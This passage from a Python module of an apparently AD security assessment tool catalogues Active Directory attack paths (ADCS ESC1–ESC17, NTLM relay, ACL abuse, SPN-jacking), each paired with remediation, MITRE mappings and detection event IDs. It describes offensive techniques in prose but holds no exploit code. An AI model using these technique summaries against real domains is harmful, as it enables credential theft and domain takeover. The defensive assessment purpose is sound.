            "Audit with: SELECT name, is_trustworthy_on FROM sys.databases "
            "WHERE is_trustworthy_on = 1 AND name NOT IN ('msdb','model','tempdb','master')."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1078.002",
        mitre_technique_name="Valid Accounts: Domain Accounts",
        detection_event_ids=("33205",),
        bh_native=False,
        bh_cypher_names=("MssqlTrustworthyDbEscalation",),
        execution_target_access_requirement="computer_reachable",
    ),
    _entry(
        "mssql_ntlmv2_theft",
        support_kind="unsupported",
        support_reason=(
            "Detected and mapped (xp_dirtree / xp_fileexist reachable). Not executed: "
            "nothing dispatches this relation, and the only xp_dirtree ADscan runs is "
            "the read-only credential-hygiene review, which never coerces "
            "authentication."
        ),
        compromise_semantics="access_capability_only",
        compromise_effort="medium",
        category="credential_access",
        description=(
            "A SQL sysadmin (or any user with EXECUTE rights on xp_dirtree / xp_fileexist) "
            "can force the SQL Server service account to authenticate to an attacker-controlled "
            "SMB share, capturing its NTLMv2 response hash. If the service account is "
            "a domain user, the hash can be cracked offline or relayed to authenticate "
            "as that account on other network resources."
        ),
        remediation_complexity="medium",
        remediation_effort=(
            "Restrict outbound SMB from SQL Server hosts via firewall rules (block TCP 445 "
            "outbound). Revoke EXECUTE on xp_dirtree, xp_fileexist, xp_subdirs from "
            "non-sysadmin roles. Run SQL Server under a Managed Service Account (MSA) or "
            "gMSA whose password cannot be cracked. "
            "Enable Extended Protection for Authentication on IIS/SMB to block relay."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1557.001",
        mitre_technique_name="Adversary-in-the-Middle: LLMNR/NBT-NS Poisoning and SMB Relay",
        detection_event_ids=("4624", "4648", "5145"),
        bh_native=False,
        bh_cypher_names=("MssqlNtlmv2Theft",),
        execution_target_access_requirement="computer_reachable",
    ),
    _entry(
        "canrdp",
        vuln_key="cross_tier_remote_session",
        source_tier_gated=True,
        support_kind="supported",
        support_reason="Confirm RDP login capability (CanRDP)",
        compromise_semantics="access_capability_only",
        compromise_effort="medium",
        category="lateral_movement",
        description="Interactive login capability via RDP",
        remediation_complexity="medium",
        remediation_effort=(
            "Remove the principal from the Remote Desktop Users group on target hosts. "
            "Restrict RDP access via GPO and firewall rules."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1021.001",
        mitre_technique_name="Remote Services: Remote Desktop Protocol",
        detection_event_ids=("4624", "4778"),
        bh_native=True,
        bh_cypher_names=("CanRDP",),
        execution_target_access_requirement="computer_reachable",
    ),
    _entry(
        "canpsremote",
        vuln_key="cross_tier_remote_session",
        source_tier_gated=True,
        support_kind="supported",
        support_reason="Confirm remote PowerShell/WinRM capability (CanPSRemote)",
        compromise_semantics="access_capability_only",
        compromise_effort="medium",
        category="lateral_movement",
        description="Remote command execution capability over WinRM/PowerShell",
        remediation_complexity="medium",
        remediation_effort=(
            "Remove the principal from the Remote Management Users group on target hosts. "
            "Restrict WinRM access via GPO and firewall rules."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1021.006",
        mitre_technique_name="Remote Services: Windows Remote Management",
        detection_event_ids=("4624", "5145", "4663"),
        bh_native=True,
        bh_cypher_names=("CanPSRemote",),
        execution_target_access_requirement="computer_reachable",
    ),
    _entry(
        "guestsession",
        support_kind="unsupported",
        support_reason=(
            "Detected and mapped (SMB guest session accepted). Not executed as a "
            "step: the guest-session share reads ADscan proves travel on ReadShare "
            "from the Unauthenticated entry."
        ),
        category="lateral_movement",
        description="Guest SMB session accepted, enabling unauthenticated share access",
        vuln_key="smb_guest_shares",
        source_tier_gated=False,
        remediation_complexity="low",
        remediation_effort=(
            "Disable guest SMB access and null sessions via GPO. "
            "Require authenticated SMB access and remove anonymous share permissions."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1135",
        mitre_technique_name="Network Share Discovery",
        detection_event_ids=("4624", "5140"),
        bh_cypher_names=("GuestSession",),
    ),
    _entry(
        "executedcom",
        vuln_key="cross_tier_remote_session",
        source_tier_gated=True,
        support_kind="unsupported",
        support_reason="Not implemented yet in ADscan",
        # A COM execution context on the host as the source user: an access
        # arrival like CanRDP / CanPSRemote, never control of the host.
        compromise_semantics="access_capability_only",
        category="lateral_movement",
        description="Remote command execution capability over DCOM",
        remediation_complexity="medium",
        remediation_effort=(
            "Remove DCOM permissions from non-privileged principals via DCOMCNFG "
            "or registry ACL hardening on target hosts."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1021.003",
        mitre_technique_name="Remote Services: Distributed Component Object Model",
        detection_event_ids=("4624", "4688"),
        bh_native=True,
        bh_cypher_names=("ExecuteDCOM",),
        execution_target_access_requirement="computer_reachable",
    ),
    # ── ADCS / PKI ──────────────────────────────────────────────────────────
    _entry(
        "adcsesc1",
        support_kind="supported",
        support_reason="Request an authentication certificate via ADCS ESC1",
        compromise_semantics="direct_target_compromise",
        compromise_effort="high",
        category="adcs",
        description="Enroll exploitable template and authenticate as target",
        vuln_key="adcs_esc1",
        source_tier_gated=True,
        remediation_complexity="medium",
        remediation_effort=(
            "Disable CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT on the certificate template, "
            "or restrict enrollment to specific privileged security groups."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1649",
        mitre_technique_name="Steal or Forge Authentication Certificates",
        detection_event_ids=("4886", "4887"),
        bh_native=True,
        bh_cypher_names=("ADCSESC1",),
    ),
    _entry(
        "adcsesc2",
        support_kind="supported",
        support_reason="Native async enrollment-agent chain via MS-ICPR",
        compromise_semantics="direct_target_compromise",
        compromise_effort="high",
        category="adcs",
        description="ADCS ESC2 privilege escalation path",
        vuln_key="adcs_esc2",
        source_tier_gated=True,
        remediation_complexity="medium",
        remediation_effort=(
            "Remove Any Purpose EKU or CA issuance rights from the template. "
            "Enable CA manager approval for issuance."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1649",
        mitre_technique_name="Steal or Forge Authentication Certificates",
        detection_event_ids=("4886", "4887"),
        bh_native=False,
        bh_cypher_names=("ADCSESC2",),
    ),
    _entry(
        "adcsesc3",
        support_kind="supported",
        support_reason="Request an agent certificate and impersonate a target via ADCS ESC3",
        compromise_semantics="direct_target_compromise",
        compromise_effort="high",
        category="adcs",
        description="Use enrollment agent cert to request impersonation certs",
        vuln_key="adcs_esc3",
        source_tier_gated=True,
        remediation_complexity="medium",
        remediation_effort=(
            "Remove enrollment agent rights from the template or restrict "
            "to a dedicated enrollment agent account with auditing and approval workflow."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1649",
        mitre_technique_name="Steal or Forge Authentication Certificates",
        detection_event_ids=("4886", "4887"),
        bh_native=True,
        bh_cypher_names=("ADCSESC3",),
    ),
    _entry(
        "adcsesc4",
        support_kind="supported",
        support_reason="Make a certificate template vulnerable via ADCS ESC4",
        compromise_semantics="direct_target_compromise",
        compromise_effort="high",
        category="adcs",
        description="Modify template permissions/configuration for abuse",
        vuln_key="adcs_esc4",
        source_tier_gated=True,
        remediation_complexity="medium",
        remediation_effort=(
            "Remove GenericWrite/WriteDACL/WriteOwner permissions from "
            "non-privileged principals on the certificate template AD object."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1649",
        mitre_technique_name="Steal or Forge Authentication Certificates",
        detection_event_ids=("5136", "4886", "4887"),
        bh_native=True,
        bh_cypher_names=("ADCSESC4",),
    ),
    _entry(
        "adcsesc5",
        support_kind="supported",
        support_reason=(
            "Native CA private-key backup and offline certificate forge, with full "
            "environment-change disclosure of the exfiltrated CA key, the forged "
            "certificate, and the transient host artifacts"
        ),
        compromise_semantics="direct_target_compromise",
        compromise_effort="high",
        category="adcs",
        description="ADCS ESC5 privilege escalation path",
        vuln_key="adcs_esc5",
        source_tier_gated=True,
        remediation_complexity="medium",
        remediation_effort=(
            "Restrict ACL permissions on CA objects and PKI containers in AD. "
            "Remove non-privileged write access to CA configuration objects."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1649",
        mitre_technique_name="Steal or Forge Authentication Certificates",
        detection_event_ids=("7045", "4663"),
        bh_native=False,
        bh_cypher_names=("ADCSESC5",),
    ),
    _entry(
        "adcsesc6",
        support_kind="supported",
        support_reason="Native async EDITF_ATTRIBUTESUBJECTALTNAME2 exploitation",
        compromise_semantics="direct_target_compromise",
        compromise_effort="high",
        category="adcs",
        description="ADCS ESC6 privilege escalation path",
        vuln_key="adcs_esc6",
        source_tier_gated=True,
        remediation_complexity="high",
        remediation_effort=(
            "Remove EDITF_ATTRIBUTESUBJECTALTNAME2 flag from the CA via certutil. "
            "Requires CA service restart and testing. May break applications using this flag."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1649",
        mitre_technique_name="Steal or Forge Authentication Certificates",
        detection_event_ids=("4886", "4887"),
        bh_native=True,
        bh_cypher_names=("ADCSESC6a", "ADCSESC6b"),
    ),
    _entry(
        "adcsesc7",
        support_kind="supported",
        support_reason="Native async ManageCA via LDAP then SubCA cert request",
        compromise_semantics="direct_target_compromise",
        compromise_effort="high",
        category="adcs",
        description="ADCS ESC7 privilege escalation path",
        vuln_key="adcs_esc7",
        source_tier_gated=True,
        remediation_complexity="high",
        remediation_effort=(
            "Remove the ManageCA or ManageCertificates rights from non-privileged principals. "
            "Audit CA officer and manager role assignments."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1649",
        mitre_technique_name="Steal or Forge Authentication Certificates",
        detection_event_ids=("4886", "4887", "4882", "5136"),
        bh_native=False,
        bh_cypher_names=("ADCSESC7",),
    ),
    _entry(
        "adcsesc8",
        support_kind="supported",
        support_reason="Native async coercion plus SMB-to-HTTP ADCS relay",
        compromise_semantics="direct_target_compromise",
        compromise_effort="high",
        category="adcs",
        description="ADCS ESC8 privilege escalation path",
        vuln_key="adcs_esc8",
        source_tier_gated=True,
        remediation_complexity="high",
        remediation_effort=(
            "Enforce HTTPS on all CA web enrollment endpoints. "
            "Enable Extended Protection for Authentication (EPA) on IIS. "
            "Disable HTTP enrollment. May require IIS and CA reconfiguration."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1649",
        mitre_technique_name="Steal or Forge Authentication Certificates",
        # 5137: the ADIDNS record the Kerberos relay registers for its listener.
        detection_event_ids=("4886", "4887", "5137"),
        bh_native=False,
        bh_cypher_names=("ADCSESC8",),
        execution_relation_alias="coerceandrelayntlmtoadcs",
    ),
    _entry(
        "adcsesc9",
        support_kind="supported",
        support_reason="Native async UPN manipulation via LDAP + shadow credentials chain",
        compromise_semantics="direct_target_compromise",
        compromise_effort="high",
        category="adcs",
        description="ADCS ESC9 privilege escalation path",
        vuln_key="adcs_esc9",
        source_tier_gated=True,
        remediation_complexity="high",
        remediation_effort=(
            "Deploy KB5014754 and set StrongCertificateBindingEnforcement=2 on all DCs. "
            "Restrict write access to UPN attributes. "
            "Requires thorough testing before full enforcement."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1649",
        mitre_technique_name="Steal or Forge Authentication Certificates",
        detection_event_ids=("5136", "4886", "4887"),
        bh_native=True,
        bh_cypher_names=("ADCSESC9a", "ADCSESC9b"),
    ),
    _entry(
        "adcsesc10",
        support_kind="unsupported",
        support_reason="Not implemented yet in ADscan",
        compromise_semantics="direct_target_compromise",
        compromise_effort="high",
        category="adcs",
        description="ADCS ESC10 privilege escalation path",
        vuln_key="adcs_esc10",
        source_tier_gated=True,
        remediation_complexity="high",
        remediation_effort=(
            "Set StrongCertificateBindingEnforcement=2 on all DCs. "
            "Remove registry compat mode. May break legacy certificate-based auth."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1649",
        mitre_technique_name="Steal or Forge Authentication Certificates",
        detection_event_ids=("4886", "4887"),
        bh_native=True,
        bh_cypher_names=("ADCSESC10a", "ADCSESC10b"),
    ),
    _entry(
        "adcsesc11",
        support_kind="supported",
        support_reason="Native async coercion plus SMB-to-RPC ADCS relay",
        compromise_semantics="direct_target_compromise",
        compromise_effort="high",
        category="adcs",
        description="ADCS ESC11 privilege escalation path",
        vuln_key="adcs_esc11",
        source_tier_gated=True,
        remediation_complexity="high",
        remediation_effort=(
            "Set the IF_ENFORCEENCRYPTICERTREQUEST flag on the CA so its RPC (ICPR) "
            "enrollment interface accepts only encrypted requests, then restart the "
            "certificate service."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1649",
        mitre_technique_name="Steal or Forge Authentication Certificates",
        detection_event_ids=("4886", "4887"),
        bh_native=False,
        bh_cypher_names=("ADCSESC11",),
    ),
    _entry(
        "adcsesc12",
        support_kind="unsupported",
        support_reason=(
            "ESC12 detection is read-only. A proven local administrator of the "
            "CA host reads the CA key storage provider and whether a YubiHSM "
            "password is stored (its size only, never its value). ADscan does "
            "not use the CA key or change the environment, so no rollback is "
            "involved."
        ),
        compromise_semantics="direct_target_compromise",
        compromise_effort="high",
        category="adcs",
        description=(
            "ADCS ESC12, a CA private key held in a YubiHSM2 whose key "
            "storage provider password is stored in clear text on the CA host"
        ),
        vuln_key="adcs_esc12",
        source_context_requirement="local_admin_session",
        source_tier_gated=False,
        remediation_complexity="medium",
        remediation_effort=(
            "Restrict read access to the YubiHSM registry key on the CA host to "
            "SYSTEM, limit local administration and interactive logon on the CA "
            "host to PKI administrators, and rotate the HSM authentication key "
            "once access is reduced."
        ),
        can_fully_mitigate=False,
        mitre_technique_id="T1649",
        mitre_technique_name="Steal or Forge Authentication Certificates",
        detection_event_ids=("5145", "4656", "4663", "4886", "4887"),
        bh_native=False,
        bh_cypher_names=("ADCSESC12",),
    ),
    _entry(
        "adcsesc13",
        support_kind="supported",
        support_reason="Enrolls a certificate from the abusable template, then authenticates with the linked group membership.",
        compromise_semantics="direct_target_compromise",
        compromise_effort="high",
        category="adcs",
        description="ADCS ESC13 effective linked-group membership path",
        vuln_key="adcs_esc13",
        source_tier_gated=True,
        remediation_complexity="medium",
        remediation_effort=(
            "Remove OID group link from the issuance policy on the template, "
            "or restrict enrollment rights to prevent unauthorized group membership acquisition."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1649",
        mitre_technique_name="Steal or Forge Authentication Certificates",
        detection_event_ids=("4886", "4887"),
        bh_native=True,
        bh_cypher_names=("ADCSESC13",),
    ),
    _entry(
        "adcsesc14",
        support_kind="supported",
        support_reason="Native async altSecurityIdentities X509 binding write",
        compromise_semantics="direct_target_compromise",
        compromise_effort="high",
        category="adcs",
        description="ADCS ESC14 privilege escalation path",
        vuln_key="adcs_esc14",
        source_tier_gated=True,
        remediation_complexity="high",
        remediation_effort=(
            "Remove weak explicit certificate mappings from altSecurityIdentities, "
            "and enforce strong certificate binding."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1649",
        mitre_technique_name="Steal or Forge Authentication Certificates",
        detection_event_ids=("5136", "4886", "4887", "4741"),
        bh_native=False,
        bh_cypher_names=("ADCSESC14",),
    ),
    _entry(
        "adcsesc15",
        support_kind="supported",
        support_reason="Native async application-policy OID injection enrollment chain",
        compromise_semantics="direct_target_compromise",
        compromise_effort="high",
        category="adcs",
        description="ADCS ESC15 privilege escalation path",
        vuln_key="adcs_esc15",
        source_tier_gated=True,
        remediation_complexity="medium",
        remediation_effort=(
            "Upgrade the certificate template schema version to v2 or higher, "
            "which requires explicit EKU specification and prevents schema-v1 authentication abuse."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1649",
        mitre_technique_name="Steal or Forge Authentication Certificates",
        detection_event_ids=("4886", "4887", "5136"),
        bh_native=False,
        bh_cypher_names=("ADCSESC15",),
    ),
    _entry(
        "adcsesc16",
        support_kind="unsupported",
        support_reason="Not implemented yet in ADscan",
        compromise_semantics="direct_target_compromise",
        compromise_effort="high",
        category="adcs",
        description="ADCS ESC16 privilege escalation path",
        vuln_key="adcs_esc16",
        source_tier_gated=True,
        remediation_complexity="high",
        remediation_effort=(
            "Re-enable szOID_NTDS_CA_SECURITY_EXT on the CA and enforce strong "
            "certificate binding on domain controllers."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1649",
        mitre_technique_name="Steal or Forge Authentication Certificates",
        detection_event_ids=("4886", "4887"),
        bh_native=False,
        bh_cypher_names=("ADCSESC16",),
    ),
    _entry(
        "adcsesc17",
        support_kind="unsupported",
        support_reason="Not implemented yet in ADscan",
        compromise_semantics="indirect_target_compromise",
        compromise_effort="high",
        category="adcs",
        description="ADCS ESC17 privilege escalation path",
        vuln_key="adcs_esc17",
        source_tier_gated=True,
        remediation_complexity="high",
        remediation_effort=(
            "Restrict enrollment on Server Authentication templates and disable "
            "enrollee-supplied subject names where not strictly required."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1557",
        mitre_technique_name="Adversary-in-the-Middle",
        detection_event_ids=("4886", "4887"),
        bh_native=False,
        bh_cypher_names=("ADCSESC17",),
    ),
    _entry(
        "certighost",
        support_kind="unsupported",
        support_reason=(
            "Certighost detection is read-only (CA policy flag plus host "
            "patch-level analysis); exploitation is not automated in ADscan and "
            "does not change the environment, so no rollback is involved."
        ),
        compromise_semantics="direct_target_compromise",
        compromise_effort="high",
        category="adcs",
        description=(
            "Certighost (CVE-2026-54121): the certificate authority chase "
            "fallback trusts a requester-supplied domain controller, letting a "
            "standard user obtain a certificate that authenticates as a domain "
            "controller"
        ),
        vuln_key="certighost",
        # The request comes from an ordinary domain account (narrative above).
        source_context_requirement="user_credentials",
        source_tier_gated=False,
        remediation_complexity="low",
        remediation_effort=(
            "Apply the July 2026 update on the certificate authority host and "
            "disable the chase fallback by clearing the EDITF_ENABLECHASECLIENTDC "
            "policy flag, then restart the CA service."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1649",
        mitre_technique_name="Steal or Forge Authentication Certificates",
        detection_event_ids=(
            "4741",
            "4886",
            "4887",
            "4768",
            "4769",
            "4662",
            "4624",
        ),
        bh_native=False,
    ),
    _entry(
        "coerceandrelayntlmtoadcs",
        support_kind="supported",
        support_reason="Native async coercion plus ADCS NTLM relay",
        compromise_semantics="direct_target_compromise",
        compromise_effort="high",
        category="adcs",
        description="Coerce NTLM authentication and relay it to ADCS endpoints",
        remediation_complexity="high",
        remediation_effort=(
            "Enable EPA on all ADCS HTTP endpoints. Enforce HTTPS. "
            "Block coercion techniques at the firewall (disable vulnerable RPC services on DCs)."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1557.001",
        mitre_technique_name="Adversary-in-the-Middle: LLMNR/NBT-NS Poisoning and SMB Relay",
        detection_event_ids=("4768", "4886", "4887"),
        bh_native=True,
        bh_cypher_names=("CoerceAndRelayNTLMToADCS",),
    ),
    # ── ACL / Object control ─────────────────────────────────────────────────
    _entry(
        "genericall",
        support_kind="supported",
        support_reason="ACL/ACE abuse (GenericAll)",
        compromise_semantics="direct_target_compromise",
        compromise_effort="immediate",
        category="acl_ace",
        description="Full object control over target principal/object",
        vuln_key="excessive_cross_tier_rights",
        source_tier_gated=True,
        remediation_complexity="medium",
        remediation_effort=(
            "For each affected object listed in the per-path remediation steps and the "
            "affected-assets appendix, remove the over-privileged GenericAll ACE. Read the "
            "object's ACL with `Get-Acl` or `dsacls`, identify the offending principal's "
            "full-control entry, and remove it. Where the principal legitimately needs delegated "
            "rights, grant back only the specific scoped rights the delegation requires through "
            "the Delegation of Control wizard or a narrowly scoped ACE, never full control. Audit "
            "high-value object ACLs on a regular schedule so unnecessary full-control grants do "
            "not reappear. The exact object distinguished name and the principal to remove for "
            "each finding are given in the per-path remediation steps."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1098",
        mitre_technique_name="Account Manipulation",
        detection_event_ids=("5136", "4662", "4723", "4724", "4722", "5138", "4741"),
        bh_native=True,
        bh_cypher_names=("GenericAll",),
        is_acl_edge=True,
    ),
    _entry(
        "genericwrite",
        support_kind="supported",
        support_reason="ACL/ACE abuse (GenericWrite)",
        compromise_semantics="direct_target_compromise",
        compromise_effort="low",
        category="acl_ace",
        description="Write permissions over target object attributes",
        vuln_key="excessive_cross_tier_rights",
        source_tier_gated=True,
        remediation_complexity="medium",
        remediation_effort=(
            "For each affected object listed in the per-path remediation steps and the "
            "affected-assets appendix, remove the over-privileged GenericWrite ACE. Read the "
            "object's ACL with `Get-Acl` or `dsacls`, locate the offending principal's write "
            "entry, and remove it. If the principal legitimately needs to write, grant back only "
            "the specific attributes the delegation requires with a scoped property-write ACE, "
            "not write access across the whole object. Three attributes each hand over the "
            "account on their own: msDS-KeyCredentialLink, servicePrincipalName and "
            "msDS-AllowedToActOnBehalfOfOtherIdentity. Clear any value already written to those "
            "three before removing the ACE, or the takeover survives the fix. The exact object "
            "distinguished name and the principal to remove for each finding are given in the "
            "per-path remediation steps."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1098",
        mitre_technique_name="Account Manipulation",
        detection_event_ids=("5136", "4722", "5138", "4741"),
        bh_native=True,
        bh_cypher_names=("GenericWrite",),
        is_acl_edge=True,
    ),
    _entry(
        "owns",
        support_kind="supported",
        support_reason="ACL/ACE abuse (Owns → dacledit FullControl → target-specific chain)",
        compromise_semantics="direct_target_compromise",
        compromise_effort="immediate",
        category="acl_ace",
        description="Object ownership grants implicit GenericAll-equivalent rights",
        vuln_key="excessive_cross_tier_rights",
        source_tier_gated=True,
        remediation_complexity="medium",
        remediation_effort=(
            "Transfer object ownership to Domain Admins or SYSTEM. "
            "Audit ownership of high-value objects (GPOs, OUs, user/computer accounts)."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1098",
        mitre_technique_name="Account Manipulation",
        detection_event_ids=("4662", "5136", "4722", "4741"),
        bh_native=True,
        bh_cypher_names=("Owns",),
        is_acl_edge=True,
    ),
    _entry(
        "forcechangepassword",
        support_kind="supported",
        support_reason="ACL/ACE abuse (ForceChangePassword)",
        compromise_semantics="direct_target_compromise",
        compromise_effort="immediate",
        category="acl_ace",
        description="Reset target account password without current password",
        vuln_key="excessive_cross_tier_rights",
        source_tier_gated=True,
        remediation_complexity="low",
        remediation_effort=(
            "Remove ForceChangePassword (User-Force-Change-Password extended right) "
            "from the target user's ACL for non-privileged principals."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1098",
        mitre_technique_name="Account Manipulation",
        detection_event_ids=("4723", "4724"),
        bh_native=True,
        bh_cypher_names=("ForceChangePassword",),
        is_acl_edge=True,
    ),
    _entry(
        "addself",
        support_kind="supported",
        support_reason="ACL/ACE abuse (AddSelf)",
        compromise_semantics="direct_target_compromise",
        compromise_effort="low",
        category="acl_ace",
        description="Self-add to controlled group under permissive ACL",
        vuln_key="excessive_cross_tier_rights",
        source_tier_gated=True,
        remediation_complexity="low",
        remediation_effort=(
            "Remove Self-Membership right from non-privileged principals on the target group."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1098",
        mitre_technique_name="Account Manipulation",
        detection_event_ids=("4728", "4732", "4756"),
        bh_native=True,
        bh_cypher_names=("AddSelf",),
        is_acl_edge=True,
    ),
    _entry(
        "addmember",
        support_kind="supported",
        support_reason="ACL/ACE abuse (AddMember)",
        compromise_semantics="direct_target_compromise",
        compromise_effort="low",
        category="acl_ace",
        description="Add arbitrary members to target group",
        vuln_key="excessive_cross_tier_rights",
        source_tier_gated=True,
        remediation_complexity="low",
        remediation_effort=(
            "Remove AddMember rights from non-privileged principals on the target group. "
            "Monitor group membership changes for privileged groups."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1098",
        mitre_technique_name="Account Manipulation",
        detection_event_ids=("4728", "4732", "4756"),
        bh_native=True,
        bh_cypher_names=("AddMember",),
        is_acl_edge=True,
    ),
    _entry(
        "readgmsapassword",
        support_kind="supported",
        support_reason="ACL/ACE abuse (ReadGMSAPassword)",
        compromise_semantics="direct_target_compromise",
        compromise_effort="low",
        category="acl_ace",
        description="Read gMSA managed password material",
        vuln_key="gmsa_readable",
        source_tier_gated=True,
        remediation_complexity="low",
        remediation_effort=(
            "Restrict PrincipalsAllowedToRetrieveManagedPassword to only the specific "
            "service hosts that require the gMSA password."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1555",
        mitre_technique_name="Credentials from Password Stores",
        detection_event_ids=("4662",),
        bh_native=True,
        bh_cypher_names=("ReadGMSAPassword",),
        is_acl_edge=True,
    ),
    _entry(
        "readlapspassword",
        support_kind="supported",
        support_reason="ACL/ACE abuse (ReadLAPSPassword)",
        compromise_semantics="access_capability_only",
        compromise_effort="low",
        category="acl_ace",
        description="Read LAPS local administrator password",
        vuln_key="laps_readable",
        source_tier_gated=True,
        remediation_complexity="low",
        remediation_effort=(
            "Restrict read access on ms-Mcs-AdmPwd (legacy LAPS) or "
            "msLAPS-Password (Windows LAPS) to authorized IT admin groups only via AD ACL."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1555",
        mitre_technique_name="Credentials from Password Stores",
        detection_event_ids=("4662",),
        bh_native=True,
        bh_cypher_names=("ReadLAPSPassword",),
        is_acl_edge=True,
    ),
    _entry(
        "synclapspassword",
        support_kind="unsupported",
        support_reason="Not implemented yet in ADscan",
        category="acl_ace",
        description="Read/replicate LAPS password material",
        vuln_key="laps_readable",
        source_tier_gated=True,
        remediation_complexity="low",
        remediation_effort=(
            "Restrict SyncLAPSPassword (DS-Sync-LAPS-Password) right to LAPS admin groups only."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1555",
        mitre_technique_name="Credentials from Password Stores",
        detection_event_ids=("4662",),
        bh_native=True,
        bh_cypher_names=("SyncLAPSPassword",),
        is_acl_edge=True,
    ),
    _entry(
        "writedacl",
        support_kind="supported",
        support_reason="ACL/ACE abuse (WriteDacl)",
        compromise_semantics="direct_target_compromise",
        compromise_effort="low",
        category="acl_ace",
        description="Rewrite ACLs to grant further privileges",
        vuln_key="excessive_cross_tier_rights",
        source_tier_gated=True,
        remediation_complexity="medium",
        remediation_effort=(
            "For each affected object listed in the per-path remediation steps and the "
            "affected-assets appendix, remove the over-privileged WriteDACL right. Read the "
            "object's ACL with `Get-Acl` or `dsacls`, identify the offending principal, and "
            "remove its write-DACL entry. WriteDACL on the domain object is especially "
            "dangerous: the principal can rewrite the domain ACL to grant itself the "
            "directory-replication rights (DS-Replication-Get-Changes and "
            "DS-Replication-Get-Changes-All) that enable a full credential replication of the "
            "domain, so treat any non-Tier-0 principal that holds it as a route to domain "
            "compromise. Enable AdminSDHolder (SDProp) protection on privileged accounts so "
            "their ACLs are restored automatically. The exact object distinguished name and the "
            "principal to remove for each finding are given in the per-path remediation steps."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1098",
        mitre_technique_name="Account Manipulation",
        detection_event_ids=("5136",),
        bh_native=True,
        bh_cypher_names=("WriteDacl",),
        is_acl_edge=True,
    ),
    _entry(
        "writeowner",
        support_kind="supported",
        support_reason="ACL/ACE abuse (WriteOwner)",
        compromise_semantics="direct_target_compromise",
        compromise_effort="low",
        category="acl_ace",
        description="Take ownership to unlock privilege escalation",
        vuln_key="excessive_cross_tier_rights",
        source_tier_gated=True,
        remediation_complexity="medium",
        remediation_effort=(
            "For each affected object listed in the per-path remediation steps and the "
            "affected-assets appendix, remove the over-privileged WriteOwner right. Read the "
            "object's ACL with `Get-Acl` or `dsacls` and remove the offending principal's "
            "write-owner entry. WriteOwner lets the principal make itself the object's owner, "
            "and an owner can rewrite the object's DACL to grant itself full control, so the "
            "right is a two-step route to complete object takeover. Confirm each affected "
            "object's owner is Domain Admins or SYSTEM and reset it with `Set-Acl` where it is "
            "not. The exact object distinguished name and the principal to remove for each "
            "finding are given in the per-path remediation steps."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1098",
        mitre_technique_name="Account Manipulation",
        detection_event_ids=("5136",),
        bh_native=True,
        bh_cypher_names=("WriteOwner",),
        is_acl_edge=True,
    ),
    _entry(
        "writeaccountrestrictions",
        support_kind="supported",
        support_reason="ACL/ACE abuse (WriteAccountRestrictions -> RBCD on Computer targets)",
        compromise_semantics="direct_target_compromise",
        compromise_effort="low",
        category="acl_ace",
        description=(
            "Modify account-restriction property sets on the target user/computer object"
        ),
        vuln_key="excessive_cross_tier_rights",
        source_tier_gated=True,
        remediation_complexity="medium",
        remediation_effort=(
            "Remove WriteAccountRestrictions from non-privileged principals on the "
            "target object. Restrict delegated property-set writes on privileged "
            "user and computer objects."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1098",
        mitre_technique_name="Account Manipulation",
        detection_event_ids=("5136", "4662", "4722", "5138", "4741"),
        bh_native=True,
        bh_cypher_names=("WriteAccountRestrictions",),
        is_acl_edge=True,
    ),
    _entry(
        "writespn",
        support_kind="supported",
        support_reason="ACL/ACE abuse (WriteSPN / targeted Kerberoast)",
        compromise_semantics="direct_target_compromise",
        compromise_effort="high",
        category="acl_ace",
        description="Set SPN to force kerberoastable ticket generation",
        vuln_key="excessive_cross_tier_rights",
        source_tier_gated=True,
        remediation_complexity="low",
        remediation_effort=(
            "Remove write access to servicePrincipalName attribute for non-privileged principals. "
            "Prevents targeted Kerberoasting via SPN injection."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1558.003",
        mitre_technique_name="Steal or Forge Kerberos Tickets: Kerberoasting",
        detection_event_ids=("5136",),
        bh_native=True,
        bh_cypher_names=("WriteSPN",),
        is_acl_edge=True,
    ),
    _entry(
        "spnjack",
        support_kind="supported",
        support_reason=(
            "SPN-jacking + constrained delegation with protocol transition. The "
            "principal holds msDS-AllowedToDelegateTo plus TrustedToAuthForDelegation "
            "(T2A4D) and servicePrincipalName-write over a target computer. It "
            "relocates its delegated SPN onto the target (delspn from the current "
            "owner, addspn onto the target), then S4U2Self+S4U2Proxy and an "
            "altservice sname rewrite to obtain a service ticket against the target "
            "as any user (e.g. Administrator). Deterministic. No offline crack."
        ),
        compromise_semantics="direct_target_compromise",
        compromise_effort="low",
        category="delegation",
        description=(
            "Compromise a computer by hijacking a delegated SPN: move the SPN the "
